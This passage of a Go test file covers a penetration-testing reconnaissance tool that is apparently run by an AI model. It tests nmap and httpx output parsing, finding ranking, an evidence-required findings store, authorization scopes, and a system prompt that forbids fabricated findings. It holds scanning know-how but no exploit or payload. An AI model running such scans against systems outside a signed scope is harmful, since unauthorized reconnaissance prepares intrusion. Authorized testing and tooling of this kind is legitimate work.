<nmaprun><host><address addr="10.0.0.5" addrtype="ipv4"/><ports>
<port protocol="tcp" portid="22"><state state="open"/><service name="ssh" product="OpenSSH" version="9.6"/></port>
<port protocol="tcp" portid="8080"><state state="filtered"/><service name="http-proxy"/></port>
<port protocol="tcp" portid="3306"><state state="open"/><service name="mysql"/></port>
</ports></host></nmaprun>`)
	if err != nil {
		t.Fatal(err)
	}
	if len(obs) != 2 {
		t.Fatalf("want 2 open ports, got %d: %+v", len(obs), obs)
	}
	if obs[0].Host != "10.0.0.5" || obs[0].Port != 22 || obs[0].Service != "ssh" {
		t.Fatalf("first observation: %+v", obs[0])
	}
	if !strings.Contains(obs[0].Raw, `portid="22"`) {
		t.Fatalf("the raw evidence is not the port element: %q", obs[0].Raw)
	}
	sev, why := SeverityOf(obs[1])
	if sev != "low" || !strings.Contains(why, "exposed") {
		t.Fatalf("mysql exposure should be a low finding with a reason, got %s %q", sev, why)
	}
}

func TestParseNmapXMLRejectsGarbage(t *testing.T) {
	if _, err := ParseNmapXML("nmap: command not found"); err == nil {
		t.Fatal("output with no nmaprun must be an error, not an empty result")
	}
	if _, err := ParseNmapXML(`<nmaprun><host>`); err == nil {
		t.Fatal("truncated XML must be an error")
	}
}

func TestParseHttpxJSONL(t *testing.T) {
	obs, err := ParseHttpxJSONL(`{"url":"http://10.0.0.5/","status_code":200,"title":"Acme","tech":["nginx"],"webserver":"nginx"}
not json at all
{"url":"http://10.0.0.5/x","status_code":404}`)
	if len(obs) != 2 {
		t.Fatalf("want 2 readable lines, got %d", len(obs))
	}
	if err == nil {
		t.Fatal("a line that did not parse must be reported, not swallowed")
	}
	if !strings.Contains(err.Error(), "did not parse") {
		t.Fatalf("the error should say what happened: %v", err)
	}
	if obs[0].Title != "Acme" || obs[0].Status != 200 {
		t.Fatalf("first observation: %+v", obs[0])
	}
}

func TestRankOrdersBySeverityThenConfidence(t *testing.T) {
	fs := []Finding{
		{ID: "a", Severity: "info", Confidence: ConfidenceObserved, Target: "b"},
		{ID: "b", Severity: "low", Confidence: ConfidenceObserved, Target: "b"},
		{ID: "c", Severity: "low", Confidence: ConfidenceConfirmed, Target: "a"},
		{ID: "d", Severity: "high", Confidence: ConfidenceUnverified, Target: "a"},
	}
	ranked := Rank(fs)
	got := make([]string, 0, len(ranked))
	for _, f := range ranked {
		got = append(got, f.ID)
	}
	want := []string{"d", "c", "b", "a"}
	for i := range want {
		if got[i] != want[i] {
			t.Fatalf("rank order %v, want %v", got, want)
		}
	}
}

// A store that cannot say which line of output supports a claim is not allowed
// to hold one. This is the store's own copy of the rule, so it holds even if a
// caller forgets.
func TestStoreRefusesUnsupportedFindings(t *testing.T) {
	dir := t.TempDir()
	st, err := OpenStore(FindingsPathFor(dir))
	if err != nil {
		t.Fatal(err)
	}
	_, err = st.Add(Finding{Title: "x", Severity: "high", Confidence: ConfidenceObserved, Target: "10.0.0.5", Technique: "enum",
		Evidence: Evidence{Tool: "nmap", Argv: []string{"-sV"}, Target: "10.0.0.5"}})
	if err == nil {
		t.Fatal("a finding with no raw output was stored")
	}
	if !strings.Contains(err.Error(), "raw output") {
		t.Fatalf("the error should name what is missing: %v", err)
	}
}

// The real XML nmap 6.49BETA1 produced when its NSE engine was missing: valid
// XML, a host, no ports, and a runstats element that says the scan failed.
const nmapFailedRun = `<?xml version="1.0" encoding="UTF-8"?>
<nmaprun scanner="nmap" args="nmap -oX - -T3 -Pn -sV --version-light 10.0.0.5">
<host><status state="up"/><address addr="10.0.0.5" addrtype="ipv4"/><ports></ports></host>
<runstats><finished time="1" summary="Nmap done" elapsed="0.1" exit="error" errormsg="NSE: failed to initialize the script engine:&#xa;could not locate nse_main.lua"/></runstats>
</nmaprun>`

func TestParseNmapXMLReportsAFailedScan(t *testing.T) {
	obs, err := ParseNmapXML(nmapFailedRun)
	if err == nil {
		t.Fatal("a failed scan parsed as a clean result")
	}
	if len(obs) != 0 {
		t.Fatalf("a failed scan produced %d observations", len(obs))
	}
	var se *ScanError
	if !errors.As(err, &se) {
		t.Fatalf("the error is not a ScanError: %T %v", err, err)
	}
	if se.Exit != "error" {
		t.Fatalf("exit was %q", se.Exit)
	}
	if !strings.Contains(err.Error(), "nse_main.lua") {
		t.Fatalf("the error does not carry nmap's own reason: %v", err)
	}
	if !se.ScriptEngine() {
		t.Fatal("the NSE cause was not recognised, so the retry without -sV cannot happen")
	}
}

// A successful run still parses, and its runstats are not a failure.
func TestParseNmapXMLAcceptsASuccessfulRun(t *testing.T) {
	obs, err := ParseNmapXML(`<nmaprun><host><address addr="10.0.0.5" addrtype="ipv4"/><ports>
<port protocol="tcp" portid="22"><state state="open"/><service name="ssh"/></port></ports></host>
<runstats><finished exit="success"/></runstats></nmaprun>`)
	if err != nil {
		t.Fatal(err)
	}
	if len(obs) != 1 || obs[0].Port != 22 {
		t.Fatalf("observations: %+v", obs)
	}
}

func TestVersionLineSkipsBanners(t *testing.T) {
	cases := []struct{ tool, out, want string }{
		{"nmap", "\nNmap version 6.49BETA1 ( https://nmap.org )\nPlatform: x86_64\n", "Nmap version 6.49BETA1 ( https://nmap.org )"},
		{"httpx", "   __    __  __       _  __\n  / /_  / /_/ /_____ | |/ /\n\n\t\tprojectdiscovery.io\n\nCurrent Version: v1.13.1\n", "Current Version: v1.13.1"},
	}
	for _, c := range cases {
		if got := VersionLine(c.tool, c.out); got != c.want {
			t.Fatalf("%s: got %q, want %q", c.tool, got, c.want)
		}
	}
}

func TestHTTPProbeTargetsFollowsTheScan(t *testing.T) {
	known := []Finding{
		{Target: "10.0.0.5", Port: 22, Service: "ssh"},
		{Target: "10.0.0.5", Port: 8080, Service: "http-proxy"},
		{Target: "10.0.0.5", Port: 8443, Service: "ssl/http"},
		{Target: "10.0.0.5", Port: 3306, Service: "mysql"},
	}
	got, err := HTTPProbeTargets("10.0.0.5", known)
	if err != nil {
		t.Fatal(err)
	}
	urls := []string{}
	for _, g := range got {
		urls = append(urls, g.URL)
	}
	want := []string{"http://10.0.0.5:8080", "https://10.0.0.5:8443"}
	if len(urls) != len(want) || urls[0] != want[0] || urls[1] != want[1] {
		t.Fatalf("targets %v, want %v", urls, want)
	}
	if !strings.Contains(got[0].Why, "http-proxy") {
		t.Fatalf("the reason is not recorded: %q", got[0].Why)
	}

	// An explicit URL is used as given, not widened to the scanned ports.
	one, err := HTTPProbeTargets("http://10.0.0.5:9000/x", known)
	if err != nil || len(one) != 1 || one[0].URL != "http://10.0.0.5:9000/x" {
		t.Fatalf("explicit URL: %+v %v", one, err)
	}

	// Nothing scanned means nothing to probe: no guess at port 80.
	if _, err := HTTPProbeTargets("10.0.0.9", known); err == nil {
		t.Fatal("an unscanned host was probed on a guess")
	}
}

// The one thing the whole design is against is a fabricated finding, including
// in the prose summary. A weak model will name a port it never saw unless the
// prompt forbids it.
func TestSystemPromptForbidsNamingWhatWasNotFound(t *testing.T) {
	g, err := Load(ScopePathFor(t.TempDir()))
	if err == nil && g != nil {
		t.Fatal("an empty directory produced a guard")
	}
	// A real guard, so the full prompt is rendered.
	dir := t.TempDir()
	now := time.Now().UTC()
	sc := &Scope{Engagement: "e2e", AuthorizedBy: "Ahmed",
		StartsAt: now.Add(-time.Hour).Format(time.RFC3339), EndsAt: now.Add(time.Hour).Format(time.RFC3339),
		Targets: []string{"10.0.0.5"}, Techniques: []string{TechEnum}, Confirmed: true, ConfirmedBy: "Ahmed"}
	sc.Authorization = &Authorization{AuthorizedBy: "Ahmed", Method: "typed", SignedAt: now.Format(time.RFC3339), MaxAgeDays: 90}
	sc.Authorization.ScopeSHA256 = ScopeHash(sc)
	if err := SignScope(dir, sc); err != nil {
		t.Fatal(err)
	}
	b, _ := json.Marshal(sc)
	if err := os.WriteFile(ScopePathFor(dir), b, 0o600); err != nil {
		t.Fatal(err)
	}
	guard, err := Load(ScopePathFor(dir))
	if err != nil {
		t.Fatal(err)
	}
	p := SystemPrompt(guard)
	if !strings.Contains(p, "only when it appears in the findings") {
		t.Fatalf("the prompt does not forbid naming what was not found:\n%s", p)
	}
	if !strings.Contains(p, "fabricated finding") {
		t.Fatalf("the prompt does not say what a fabricated finding is:\n%s", p)
	}
}
